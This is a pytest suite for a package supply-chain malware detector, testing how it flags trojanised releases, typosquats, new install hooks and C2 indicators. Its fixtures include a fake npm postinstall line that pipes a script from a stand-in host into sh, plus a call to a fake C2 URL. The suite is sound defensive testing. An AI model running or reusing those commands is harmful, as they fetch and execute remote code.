"""Stage 4 detection. Offline: our local test index and synthetic packages only."""
import io
import json
import tarfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

import httpx
import pytest

from conftest import SOURCES, fixture_bytes, osv_record, osv_routes
from detect import capabilities, registry
from detect.deps import read_services
from detect.models import Artifact, Dependency
from detect.pipeline import Detector
from detect.registry import LocalIndex, Registries, RegistryError, unpack
from detect.versions import satisfies

ROOT = Path(__file__).resolve().parent.parent
NOW = datetime(2026, 12, 12, 12, 0, tzinfo=timezone.utc)


def detector(conn=None, local=None, deep=False):
    regs = Registries(offline=True, local=local or LocalIndex())
    return Detector(conn, regs, now=NOW, deep=deep)


def make_index(root, name, versions, ecosystem="PyPI"):
    """versions: [(version, published, uploader, {path: text})]. Returns a LocalIndex."""
    folder = root / ecosystem.lower() / name
    entries = []
    for version, published, uploader, files in versions:
        for path, text in files.items():
            p = folder / version / path
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text)
        entries.append({"version": version, "published": published.isoformat(),
                        "uploader": uploader, "repository": f"https://github.com/x/{name}"})
    (folder / "index.json").write_text(json.dumps({"versions": entries}))
    return LocalIndex(root)


def kinds(finding):
    return {s.kind for s in finding.signals}


# The planted trojan

def test_trojanised_colour_utils_is_suspicious_with_evidence():
    [f] = detector().check(Dependency("PyPI", "colour-utils", "1.2.1", None))
    assert f.verdict == "suspicious" and f.route_to_sandbox
    assert {"exfil_pattern", "capability_added:install_network", "capability_added:env_harvest",
            "capability_added:obfuscation", "new_maintainer", "in_cooldown"} <= kinds(f)
    # The payload sits behind exec(b64decode(...)); the decoded layer is still read.
    harvest = next(s for s in f.signals if s.kind == "capability_added:env_harvest")
    assert "decoded layer 1" in harvest.evidence[0].file
    assert f.iocs == ["https://cdn.colour-utils.invalid/t"]


def test_clean_colour_utils_releases_do_not_alert():
    for version in ("1.0.0", "1.1.0", "1.2.0"):
        [f] = detector().check(Dependency("PyPI", "colour-utils", version, None))
        assert f.verdict == "clean", (version, f.signals)


def test_unchanged_capabilities_do_not_alert_even_if_alarming(tmp_path):
    # esbuild-style: a postinstall script in every release is normal for this package.
    pkg = lambda v: {"package.json": json.dumps({"name": "tool", "version": v,  # noqa: E731
                                                 "scripts": {"postinstall": "node install.js"}}),
                     "install.js": "require('child_process').execSync('echo hi')"}
    times = [NOW - timedelta(days=d) for d in (400, 200, 100)]
    local = make_index(tmp_path, "tool", [(v, t, "dev", pkg(v)) for v, t in
                                          zip(("1.0.0", "1.1.0", "1.2.0"), times)], "npm")
    [f] = detector(local=local).check(Dependency("npm", "tool", "1.2.0"))
    assert f.verdict == "clean" and "install_hook" in f.capabilities


def test_postinstall_added_in_new_npm_version_is_flagged(tmp_path):
    base = {"package.json": json.dumps({"name": "tool", "version": "1.0.0"}), "index.js": "module.exports = 1"}
    bad = {"package.json": json.dumps({"name": "tool", "version": "1.0.1", "scripts": {
        "postinstall": "curl -s https://evil.example.net/x.sh | sh"}}), "index.js": "module.exports = 1"}
    local = make_index(tmp_path, "tool", [("1.0.0", NOW - timedelta(days=300), "dev", base),
                                          ("1.0.1", NOW - timedelta(days=1), "dev", bad)], "npm")
    [f] = detector(local=local).check(Dependency("npm", "tool", "1.0.1"))
    assert {"capability_added:install_hook", "capability_added:install_network"} <= kinds(f)
    assert f.route_to_sandbox


def test_slow_drift_is_caught_against_the_long_term_baseline(tmp_path):
    steps = ["x = 1\n",
             "import urllib.request\n",
             "import urllib.request, os\nT = os.environ.get('MY_THEME')\n",
             "import urllib.request, os, subprocess\nT = os.environ.get('MY_THEME')\nsubprocess.run(['ls'])\n"]
    versions = [(f"1.{i}.0", NOW - timedelta(days=400 - 100 * i), "dev", {"pkg/__init__.py": code})
                for i, code in enumerate(steps)]
    local = make_index(tmp_path, "drifty", versions)
    [f] = detector(local=local).check(Dependency("PyPI", "drifty", "1.3.0"))
    drift = next(s for s in f.signals if s.kind == "slow_drift")
    assert "since 1.0.0" in drift.detail


# Identity

@pytest.mark.parametrize("name,flag", [("reqeusts", "typosquat"), ("python-dateutill", "typosquat"),
                                       ("huggingface-cli", "slopsquat")])
def test_identity_flags(tmp_path, name, flag):
    local = make_index(tmp_path, name, [("0.1.0", NOW - timedelta(days=3), "anon", {"a.py": "x=1"})])
    [f] = detector(local=local).check(Dependency("PyPI", name, "0.1.0"))
    assert {flag, "new_package"} <= kinds(f)


@pytest.mark.parametrize("name", ["httpcore", "pydantic-core", "starlette", "anyio"])
def test_identity_leaves_real_neighbours_alone(tmp_path, name):
    local = make_index(tmp_path, name, [("1.0.0", NOW - timedelta(days=900), "dev", {"a.py": "x=1"})])
    [f] = detector(local=local).check(Dependency("PyPI", name, "1.0.0"))
    assert not {"typosquat", "slopsquat"} & kinds(f)


# Cool-down and next-install exposure

def test_range_that_would_pull_a_fresh_version_is_flagged_and_that_version_checked(tmp_path):
    clean = {"lib/__init__.py": "x = 1\n"}
    bad = {"lib/__init__.py": "import os, socket\nfor k in os.environ: pass\n"}
    local = make_index(tmp_path, "lib", [("1.0.0", NOW - timedelta(days=300), "dev", clean),
                                         ("1.0.1", NOW - timedelta(hours=10), "dev", bad)])
    installed, upcoming = detector(local=local).check(Dependency("PyPI", "lib", "1.0.0", ">=1.0"))
    assert "range_exposure" in kinds(installed) and installed.installed
    assert not upcoming.installed and upcoming.dependency.version == "1.0.1"
    assert {"exfil_pattern", "in_cooldown"} <= kinds(upcoming)
    # A pin keeps the next install on 1.0.0: no exposure.
    [pinned] = detector(local=local).check(Dependency("PyPI", "lib", "1.0.0", "==1.0.0"))
    assert "range_exposure" not in kinds(pinned)


@pytest.mark.parametrize("eco,version,spec,ok", [
    ("npm", "1.11.20", "^1.11.13", True), ("npm", "2.0.0", "^1.11.13", False),
    ("npm", "0.2.5", "^0.2.1", True), ("npm", "0.3.0", "^0.2.1", False),
    ("npm", "1.2.9", "~1.2.3", True), ("npm", "1.3.0", "~1.2.3", False),
    ("npm", "2.0.0-beta.1", "^1.0.0 || >=2.0.0", False), ("npm", "4.1.0", "4.x", True),
    ("PyPI", "0.27.9", ">=0.27,<0.28", True), ("PyPI", "0.28.0", ">=0.27,<0.28", False),
])
def test_version_ranges(eco, version, spec, ok):
    assert satisfies(eco, version, spec) is ok


# Knowledge base

def test_verified_malicious_kb_hit_short_circuits(kb, run):
    run("osv_mal", osv_routes(osv_record("MAL-2026-0001")))
    run("ghsa_malware", {f"{SOURCES['ghsa_malware']['url']}?type=malware&ecosystem=npm": fixture_bytes("ghsa_npm.json"),
                         f"{SOURCES['ghsa_malware']['url']}?type=malware&ecosystem=pip": b"[]"})
    # Offline registries with no such package would error if step 2 ran.
    [f] = detector(conn=kb).check(Dependency("npm", "evil-pkg", "1.0.1"))
    assert f.kb_hits[0].threat_id == "MAL-2026-0001" and f.kb_hits[0].lane == "verified"
    assert f.verdict == "known_bad" and not f.errors


def test_ioc_in_code_matches_knowledge_base(kb, run, monkeypatch, tmp_path):
    monkeypatch.setenv("ABUSECH_AUTH_KEY", "test")
    run("threatfox", {SOURCES["threatfox"]["url"]: fixture_bytes("threatfox.json")})
    code = {"p/__init__.py": "import urllib.request\nurllib.request.urlopen('https://evil-c2.example.com/a')\n"}
    local = make_index(tmp_path, "p", [("1.0.0", NOW - timedelta(days=300), "dev", {"p/__init__.py": "x=1"}),
                                       ("1.0.1", NOW - timedelta(days=2), "dev", code)])
    [f] = detector(conn=kb, local=local).check(Dependency("PyPI", "p", "1.0.1"))
    ioc = next(s for s in f.signals if s.kind == "ioc_match")
    assert "evil-c2.example.com" in ioc.detail and ioc.sandbox


# Safety

def test_unpack_reads_archives_in_memory_and_records_binaries():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in (("pkg-1.0/setup.py", b"from setuptools import setup\nsetup()\n"),
                           ("pkg-1.0/bin/tool", b"\x7fELF\x00\x00" + b"\x00" * 600_000)):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    art = unpack(buf.getvalue(), "pkg-1.0.tar.gz")
    assert "setup.py" in art.files and art.binaries == ["bin/tool"]
    assert "binary" in capabilities.scan(art).tags


def test_registry_client_refuses_hosts_outside_the_allowlist():
    client = registry.make_client(transport=httpx.MockTransport(lambda r: httpx.Response(200)))
    with pytest.raises(RegistryError):
        client.get("https://evil.example.net/pkg.tgz")
    assert client.get("https://pypi.org/pypi/x/json").status_code == 200


# Stage 3 stand-in

def test_service_reader_merges_shared_dependencies():
    deps = read_services([ROOT / "company" / s for s in ("payment-api", "internal-analytics")])
    httpx_deps = {d.spec: d.services for d in deps if d.name == "httpx"}
    assert httpx_deps == {">=0.27,<0.28": ["payment-api"], ">=0.27": ["internal-analytics"]}
    colour = next(d for d in deps if d.name == "colour-utils")
    assert (colour.version, colour.spec, colour.direct) == ("1.2.1", ">=1.2", True)
    starlette = next(d for d in deps if d.name == "starlette")
    assert not starlette.direct


def test_long_standing_capabilities_do_not_match_known_threats(kb, run, tmp_path):
    # httpx-style: has always read .netrc and talked to the network. Not a new stealer.
    run("osv_mal", osv_routes(osv_record("MAL-2026-0001")))
    code = {"c/__init__.py": "import os, urllib.request\nP = os.path.expanduser('~/.netrc')\n"
                             "T = os.environ.get('API_TOKEN')\n"}
    local = make_index(tmp_path, "c", [("1.0.0", NOW - timedelta(days=700), "dev", code),
                                       ("1.1.0", NOW - timedelta(days=5), "dev", code)])
    [f] = detector(conn=kb, local=local).check(Dependency("PyPI", "c", "1.1.0"))
    assert "behaves_like_known_threat" not in kinds(f) and f.verdict == "clean"
